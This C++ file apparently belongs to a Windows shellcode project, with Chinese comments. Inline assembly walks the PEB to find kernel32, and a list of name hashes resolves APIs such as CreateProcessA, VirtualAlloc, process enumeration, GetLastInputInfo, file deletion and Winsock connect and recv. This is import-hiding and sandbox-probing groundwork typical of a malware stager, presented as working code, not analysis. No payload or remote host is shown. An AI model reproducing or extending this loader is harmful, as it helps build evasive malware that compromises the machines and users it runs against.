#include "../shellcode.h"
#include "Common.h"
HMODULE GetKernel32Base();
//FARPROC MyGetProcAddress(HMODULE hDll, char* szFuncName);
//
//int MyStrCmp(char* pDst, char* pSrc);
//
//
//int HashEncode(const char* data) {
//	DWORD hash = 0x35;
//	while (*data) {
//		hash += *data++ + (hash << 1);  // 遍历字符数组直到遇到 '\0'
//	}
//	return hash;
//}

// 跨段调用改为直接 REL32 调用，由导入脚本按最终 RVA 回填。
extern "C" LPVOID WINAPI export_FindHash(HANDLE hand, int hash);
//LPVOID FindHash(HANDLE hand, int hash) {
//	PIMAGE_DOS_HEADER Dos_Header = (PIMAGE_DOS_HEADER)hand;
//	PIMAGE_NT_HEADERS Nt_Headers = (PIMAGE_NT_HEADERS)((LPBYTE)hand + Dos_Header->e_lfanew);
//	PIMAGE_EXPORT_DIRECTORY Export_Directory = (PIMAGE_EXPORT_DIRECTORY)((LPBYTE)hand + Nt_Headers->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
//
//	DWORD* fAddr = (DWORD*)((LPBYTE)hand + Export_Directory->AddressOfFunctions);
//	DWORD* fNames = (DWORD*)((LPBYTE)hand + Export_Directory->AddressOfNames);
//	WORD* ordinal = (WORD*)((LPBYTE)hand + Export_Directory->AddressOfNameOrdinals);
//
//	for (DWORD i = 0; i < Export_Directory->NumberOfFunctions; i++) {
//		if (HashEncode((LPSTR)((LPBYTE)hand + fNames[i])) == hash) {
//			return (LPVOID)((LPBYTE)hand + fAddr[ordinal[i]]);
//		}
//	}
//	return nullptr;
//}
//
//SC_EXPORT void WINAPI export_InitEnv(PSCENV pEnv)
//{
//	//CreateFileA : 0xfd0820
//	//LockFileEx : 0x56a387
//	//UnlockFileEx : 0x32726c4
//	//CloseHandle : 0xfc97a3
//	//DeleteFileA : 0xfadcd5
//	//CreateToolhelp32Snapshot:0x2571ab35
//	//Process32FirstW : 0x541396f8
//	//Process32NextW : 0x1c0689c3
//	//_wcsicmp : 0xa5f6a
//	//WaitForSingleObject:0xaf757dae
//	//GetCurrentThread:0xf07b18ee
//	//Process32First:0x1c06878b
//	//Process32Next : 0x9578324
//	//_stricmp : 0xa63d8
//	//wcscmp:0x13888
//	//GetUserDefaultLocaleName:0xca4ac7ba
//	//GetTimeZoneInformation:0xdfa0db4a
//	//GetUserDefaultUILanguage:0xca48efe5
//	//CreateProcessA:0x1ab05617
//	//Wow64DisableWow64FsRedirection:0xe8235c46
//	//memset:0x12f86
//
//HMODULE hKernel32 = GetKernel32Base();
//	
//	pEnv->m_pfnLoadLibraryA = (PFN_LoadLibraryA)export_FindHash(hKernel32, 0x30aa4dd);//pEnv->m_pfnGetProcAddress(hKernel32, sz_LoadLibraryA);
//	pEnv->m_pfnVirtualAlloc = (PFN_VirtualAlloc)export_FindHash(hKernel32, 0x3283c47);//pEnv->m_pfnGetProcAddress(hKernel32, sz_VirtualAlloc);
//	//pEnv->m_pfnCreateFileA  = (PFN_CreateFileA)FindHash(hKernel32, 0xfd0820);
//	//pEnv->m_pfnLockFileEx = (PFN_LockFileEx)FindHash(hKernel32, 0x56a387);
//	//pEnv->m_pfnUnlockFileEx = (PFN_UnlockFileEx)FindHash(hKernel32, 0x32726c4);
//	pEnv->m_pfnCloseHandle = (PFN_CloseHandle)export_FindHash(hKernel32, 0xfc97a3);
//	//pEnv->m_pfnDeleteFileA = (PFN_DeleteFileA)FindHash(hKernel32, 0xfadcd5);
//	//pEnv->m_pfnCreateFileA = (PFN_CreateFileA)FindHash(hKernel32, 0xfd0820);
//	//pEnv->m_pfnCreateToolhelp32Snapshot = (PFN_CreateToolhelp32Snapshot)FindHash(hKernel32, 0x2571ab35);
//	//pEnv->m_pfnProcess32First = (PFN_Process32First)FindHash(hKernel32, 0x1c06878b);
//	//pEnv->m_pfnProcess32Next = (PFN_Process32Next)FindHash(hKernel32, 0x9578324);
//	pEnv->m_pGetTickCount = (PFN_GetTickCount)export_FindHash(hKernel32, 0x2f91b21);// pEnv->m_pfnGetProcAddress(hKernel32, sz_GetTickCount);
//	pEnv->m_pfnWaitForSingleObject = (PFN_WaitForSingleObject)export_FindHash(hKernel32, 0xaf757dae);
//	pEnv->m_pfnGetCurrentThread = (PFN_GetCurrentThread)export_FindHash(hKernel32, 0xf07b18ee);
//	
//	//pEnv->m_pfnGetUserDefaultUILanguage = (PFN_GetUserDefaultUILanguage)FindHash(hKernel32, 0xca48efe5);
//	pEnv->m_pfnCreateProcessA = (PFN_CreateProcessA)export_FindHash(hKernel32, 0x1ab05617);
//	
//	//pEnv->m_pfnWow64DisableWow64FsRedirection = (PFN_Wow64DisableWow64FsRedirection)FindHash(hKernel32, 0xe8235c46);
//	//CreateMutexA : 0x2f7248f
//	//GetLastError : 0x2f840b5
//	//CloseHandle : 0xfc97a3
//	//pEnv->m_pfnCreateMutexA = (PFN_CreateMutexA)FindHash(hKernel32, 0x2f7248f);
//	//pEnv->m_pfnGetLastError = (PFN_GetLastError)FindHash(hKernel32, 0x2f840b5);
//	const char* sz_user32 = "user32";
//	//char sz_user32[] = { 'u','s','e','r','3','2','\0' };
//	HMODULE hUser32 = pEnv->m_pfnLoadLibraryA(sz_user32);
//	pEnv->m_pfnMessageBoxA = (PFN_MessageBoxA)export_FindHash(hUser32, 0x103f598);//pEnv->m_pfnGetProcAddress(hUser32, sz_MessageBoxA);
//	pEnv->m_pGetLastInputInfo = (PFN_GetLastInputInfo)export_FindHash(hUser32, 0xf08ccb71);//pEnv->m_pfnGetProcAddress(hUser32, sz_GetLastInputInfo);
//
//	const char* sz_ntdll = "ntdll.dll";
//	//char sz_ntdll[] = { 'n','t','d','l','l','.','d','l','l','\0' };
//	HMODULE hntdll = pEnv->m_pfnLoadLibraryA(sz_ntdll);
//	//pEnv->m_pfn_stricmp = (PFN__stricmp)FindHash(hntdll, 0xa63d8);
//	pEnv->m_pfnmemset = (PFN_memset)export_FindHash(hntdll, 0x12f86);
//
//	const char* sz_ws2_32 = "Ws2_32.dll";
//	//char sz_ws2_32[] = { 'W','s','2','_','3','2','.','d','l','l','\0' };
//	// 加载 ws2_32.dll 动态库
//	HMODULE myWS2_32 = pEnv->m_pfnLoadLibraryA(sz_ws2_32);
//	pEnv->m_pfnWSAStartup = (PFN_WSAStartup)export_FindHash(myWS2_32, 0X55e7b1);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_WSAStartup);
//	pEnv->m_pfnSocket = (PFN_socket)export_FindHash(myWS2_32, 0x1370c);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_socket);
//	pEnv->m_pfnHtons = (PFN_htons)export_FindHash(myWS2_32, 0x6517);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_htons);
//	//pEnv->m_pfnInetPton = (PFN_inet_pton)FindHash(myWS2_32, 0x1fd729);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_inet_pton);
//	pEnv->m_pfnConnect = (PFN_connect)export_FindHash(myWS2_32, 0x37ba1);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_connect);
//	//pEnv->m_pfnClosesocket = (PFN_closesocket)FindHash(myWS2_32, 0x1199912);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_closesocket);
//	//pEnv->m_pfnWSACleanup = (PFN_WSACleanup)FindHash(myWS2_32, 0x55b1cc);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_WSACleanup);
//	pEnv->m_pfnRecv = (PFN_recv)export_FindHash(myWS2_32, 0x21f7);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_recv);
//}

SC_EXPORT void WINAPI export_InitEnv(PSCENV pEnv)
{
	//CreateFileA : 0xfd0820
	//LockFileEx : 0x56a387
	//UnlockFileEx : 0x32726c4
	//CloseHandle : 0xfc97a3
	//DeleteFileA : 0xfadcd5
	//CreateToolhelp32Snapshot:0x2571ab35
	//Process32FirstW : 0x541396f8
	//Process32NextW : 0x1c0689c3
	//_wcsicmp : 0xa5f6a
	//WaitForSingleObject:0xaf757dae
	//GetCurrentThread:0xf07b18ee
	//Process32First:0x1c06878b
	//Process32Next : 0x9578324
	//_stricmp : 0xa63d8
	//wcscmp:0x13888
	//GetUserDefaultLocaleName:0xca4ac7ba
	//GetTimeZoneInformation:0xdfa0db4a
	//GetUserDefaultUILanguage:0xca48efe5
	//CreateProcessA:0x1ab05617
	//Wow64DisableWow64FsRedirection:0xe8235c46
	//memset:0x12f86

	HMODULE hKernel32 = GetKernel32Base();
	pEnv->m_pfnLoadLibraryA = (PFN_LoadLibraryA)export_FindHash(hKernel32, 0x30aa4dd);//pEnv->m_pfnGetProcAddress(hKernel32, sz_LoadLibraryA);
	pEnv->m_pfnVirtualAlloc = (PFN_VirtualAlloc)export_FindHash(hKernel32, 0x3283c47);//pEnv->m_pfnGetProcAddress(hKernel32, sz_VirtualAlloc);
	pEnv->m_pfnCreateFileA = (PFN_CreateFileA)export_FindHash(hKernel32, 0xfd0820);
	pEnv->m_pfnLockFileEx = (PFN_LockFileEx)export_FindHash(hKernel32, 0x56a387);
	pEnv->m_pfnUnlockFileEx = (PFN_UnlockFileEx)export_FindHash(hKernel32, 0x32726c4);
	pEnv->m_pfnCloseHandle = (PFN_CloseHandle)export_FindHash(hKernel32, 0xfc97a3);
	pEnv->m_pfnDeleteFileA = (PFN_DeleteFileA)export_FindHash(hKernel32, 0xfadcd5);
	pEnv->m_pfnCreateFileA = (PFN_CreateFileA)export_FindHash(hKernel32, 0xfd0820);
	pEnv->m_pfnCreateToolhelp32Snapshot = (PFN_CreateToolhelp32Snapshot)export_FindHash(hKernel32, 0x2571ab35);
	pEnv->m_pfnProcess32First = (PFN_Process32First)export_FindHash(hKernel32, 0x1c06878b);
	pEnv->m_pfnProcess32Next = (PFN_Process32Next)export_FindHash(hKernel32, 0x9578324);
	pEnv->m_pGetTickCount = (PFN_GetTickCount)export_FindHash(hKernel32, 0x2f91b21);// pEnv->m_pfnGetProcAddress(hKernel32, sz_GetTickCount);
	pEnv->m_pfnWaitForSingleObject = (PFN_WaitForSingleObject)export_FindHash(hKernel32, 0xaf757dae);
	pEnv->m_pfnGetCurrentThread = (PFN_GetCurrentThread)export_FindHash(hKernel32, 0xf07b18ee);
	pEnv->m_pfnGetUserDefaultUILanguage = (PFN_GetUserDefaultUILanguage)export_FindHash(hKernel32, 0xca48efe5);
	pEnv->m_pfnCreateProcessA = (PFN_CreateProcessA)export_FindHash(hKernel32, 0x1ab05617);
	//pEnv->m_pfnWow64DisableWow64FsRedirection = (PFN_Wow64DisableWow64FsRedirection)export_FindHash(hKernel32, 0xe8235c46);
	//CreateMutexA : 0x2f7248f
	//GetLastError : 0x2f840b5
	//CloseHandle : 0xfc97a3
	//pEnv->m_pfnCreateMutexA = (PFN_CreateMutexA)export_FindHash(hKernel32, 0x2f7248f);
	//pEnv->m_pfnGetLastError = (PFN_GetLastError)export_FindHash(hKernel32, 0x2f840b5);
	//pEnv->m_pfnCloseHandle = (PFN_CloseHandle)export_FindHash(hKernel32, 0xfc97a3);

	char sz_user32[] = { 'u','s','e','r','3','2','\0' };
	HMODULE hUser32 = pEnv->m_pfnLoadLibraryA(sz_user32);
	pEnv->m_pfnMessageBoxA = (PFN_MessageBoxA)export_FindHash(hUser32, 0x103f598);//pEnv->m_pfnGetProcAddress(hUser32, sz_MessageBoxA);
	pEnv->m_pGetLastInputInfo = (PFN_GetLastInputInfo)export_FindHash(hUser32, 0xf08ccb71);//pEnv->m_pfnGetProcAddress(hUser32, sz_GetLastInputInfo);

	char sz_ntdll[] = { 'n','t','d','l','l','.','d','l','l','\0' };
	HMODULE hntdll = pEnv->m_pfnLoadLibraryA(sz_ntdll);
	pEnv->m_pfn_stricmp = (PFN__stricmp)export_FindHash(hntdll, 0xa63d8);
	pEnv->m_pfnmemset = (PFN_memset)export_FindHash(hntdll, 0x12f86);

	char sz_ws2_32[] = { 'W','s','2','_','3','2','.','d','l','l','\0' };
	// 加载 ws2_32.dll 动态库
	HMODULE myWS2_32 = pEnv->m_pfnLoadLibraryA(sz_ws2_32);
	pEnv->m_pfnWSAStartup = (PFN_WSAStartup)export_FindHash(myWS2_32, 0X55e7b1);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_WSAStartup);
	pEnv->m_pfnSocket = (PFN_socket)export_FindHash(myWS2_32, 0x1370c);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_socket);
	pEnv->m_pfnHtons = (PFN_htons)export_FindHash(myWS2_32, 0x6517);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_htons);
	//pEnv->m_pfnInetPton = (PFN_inet_pton)export_FindHash(myWS2_32, 0x1fd729);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_inet_pton);
	pEnv->m_pfnConnect = (PFN_connect)export_FindHash(myWS2_32, 0x37ba1);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_connect);
	pEnv->m_pfnClosesocket = (PFN_closesocket)export_FindHash(myWS2_32, 0x1199912);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_closesocket);
	pEnv->m_pfnWSACleanup = (PFN_WSACleanup)export_FindHash(myWS2_32, 0x55b1cc);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_WSACleanup);
	pEnv->m_pfnRecv = (PFN_recv)export_FindHash(myWS2_32, 0x21f7);//pEnv->m_pfnGetProcAddress(myWS2_32, sz_recv);

}

//拿kernel32模块基址
HMODULE GetKernel32Base()
{
	HMODULE hKer32 = NULL;
	__asm
	{
		mov eax, fs: [0x18] ; //TEB
		mov eax, [eax + 0x30]; //PEB
		mov eax, [eax + 0x0C];//_PEB_LDR_DATA
		mov eax, [eax + 0x0C];  // _LIST_ENTRY 主模块
		mov eax, [eax]
			mov eax, [eax]
			mov eax, dword ptr[eax + 0x18];// KERNEL32基址
		mov hKer32, eax
	}
	return hKer32;
}